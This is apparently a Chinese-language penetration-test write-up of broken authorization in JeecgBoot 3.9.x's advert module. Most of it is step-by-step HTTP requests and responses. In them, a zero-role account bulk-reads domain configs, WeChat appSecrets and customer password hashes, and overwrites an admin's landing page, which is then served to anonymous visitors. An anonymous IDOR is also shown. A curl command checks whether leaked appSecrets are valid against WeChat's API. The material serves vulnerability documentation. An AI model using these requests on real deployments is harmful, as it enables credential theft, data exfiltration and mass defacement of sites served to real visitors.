# JeecgBoot 3.9.x advert 模块：零角色 BFLA 全量读 + 跨用户写

## 前置
- JeecgBoot 3.x / Pro 3.9.x，且启用 advert 广告模块（`/v3/api-docs` 的 paths 里搜 `advert/` 即可确认）。
- 任意已登录 `sys_user` 的 `X-Access-Token`：**零角色足够**（`/sys/user/queryUserRole` 回 510）。
- 前缀 `/jeecgboot`（`/_app.config.js` → `VITE_GLOB_API_URL`）；源站直连 + `Host:` 头，`--path-as-is`，关代理；串行 ≥2.9s。

## 1. 阴性前置（证明没有功能权限）
```http
GET /jeecgboot/sys/user/queryUserRole
X-Access-Token: <low>
→ {"code":510,"message":"没有权限，请联系管理员分配权限！"}

GET /jeecgboot/sys/permission/getUserPermissionByToken
X-Access-Token: <low>
→ 200，allAuth 全文不含 advert / custom / domain / miniprogram / template
```

## 2. 读面：全量业务数据导出（一条都不该给）
| 接口 | 实测返回 |
|---|---|
| `GET /advert/domain/list` | 200 / 6,291,027 B，**904 条** domain/landingPage/reviewPage/jumpDomain/phone/juCode/juPassword |
| `GET /advert/template/list` | 200 / **257,350,994 B**（模板 HTML 全量） |
| `GET /advert/message/list` | 200 / 1,928,776 B（访客 domain/ip/location） |
| `GET /advert/miniprogram/list` | 200，26 行 appId+**appSecret**（17 个真实 `wx*`） |
| `GET /advert/custom/list` | 200，客户表含 **password 哈希 + salt** + phone |
| `GET /openapi/permission/getOpenApi` | 200 / 210,552 B（563 条内部 API 定义） |

> 判据就是「低权 token + 200 + 大体积业务数据」，不要只看 200（SPA 兜底也 200，但体积约百字节且是 HTML）。

## 3. 写面：跨用户改 admin 创建的 domain 行
```http
# admin 造一条归属自己的行
POST /jeecgboot/advert/domain/add
X-Access-Token: <admin>
{"domain":"t1.invalid","landingPage":"<div>ORIG-A</div>","reviewPage":"<div>ORIG-A</div>","status":1,"jumpStatus":0}
→ result.id = 2123578497960083457（createBy = admin 账号）

# 零角色按 id 改别人的行（无归属校验）
POST /jeecgboot/advert/domain/edit
X-Access-Token: <low>
{"id":"2123578497960083457","domain":"t1.invalid",
 "landingPage":"<div>EDITED-BY-LOW3</div>","reviewPage":"<div>EDITED-BY-LOW3</div>",
 "status":1,"jumpStatus":0}
→ 200 {"code":200,"message":"编辑成功!"}

# 回读
GET /jeecgboot/advert/domain/queryById?id=2123578497960083457   (admin)
→ landingPage=<div>EDITED-BY-LOW3</div>, updateBy=qa27078low3, createBy=qa219654pjre
```
`updateBy` 变成本人、`createBy` 仍是 admin 是跨用户写最硬的证据。

## 4. 写入被匿名分发器消费
```http
GET /jeecgboot/advert/index/page?ua=Mozilla/5.0&platform=1&host=t1.invalid&url=https://t1.invalid/&referrer=&vm=1
（零 Cookie / 零 token）
→ 200，响应体直接回吐刚写入的 landingPage / reviewPage
```
⇒ 低权账号改库 → 全站访客/广告落地页被批量篡改或劫持，属于「全站内容完整性」破坏。

## 5. 旁证：匿名 IDOR
```http
GET /jeecgboot/advert/index/getDomianById?id=<任意 id>     # 零凭据
→ 200，返回该 id 的完整 domain 配置；随机 id → result:null
```

## 6. 泄露凭据验活（非破坏性）
```bash
curl -s "https://api.weixin.qq.com/cgi-bin/token?grant_type=client_credential&appid=<appId>&secret=<appSecret>"
# 真 secret + 受限调用 → {"errcode":50002,"errmsg":"user limited rid:..."}
# 同 appid + 假 secret → {"errcode":40125,"errmsg":"invalid appsecret rid:..."}
```
有差异即证明 `appSecret` 真实有效（可进一步换 access_token 操作该小程序）。**凭据值一律不入库，用 <REDACTED>。**

## 7. 清理
```http
DELETE /advert/domain/delete?id=<自建 id>
DELETE /sys/user/delete?id=<测试零角色号 id>
```
回读 `domain/list?domain=<tag>` 为空、`custom/list` 恢复原状才收工。**不要删除存量 904 行**。

## 同族已入库条目（勿重复造）
- 匿名 `/advert/index/page` 读配置：`jeecgboot-pro-advert-index-page-unauth-host-config-oracle`
- 匿名 `/advert/index/addMessage` 写留言：`jeecgboot-pro-advert-index-addmessage-unauth-write`
- 匿名 `/advert/index/apiCallBack` 报错泄露：`jeecgboot-advert-apicallback-shiro-anon-mybatis-sqlexception`
- 本条差异：**已登录零角色**的 list/edit 面 + 跨用户写 + 凭据批量导出，属另一层鉴权缺陷（Anonymous vs BFLA）。

## 脚本
见同条目落盘 `advert_bfla_crossuser.py`。
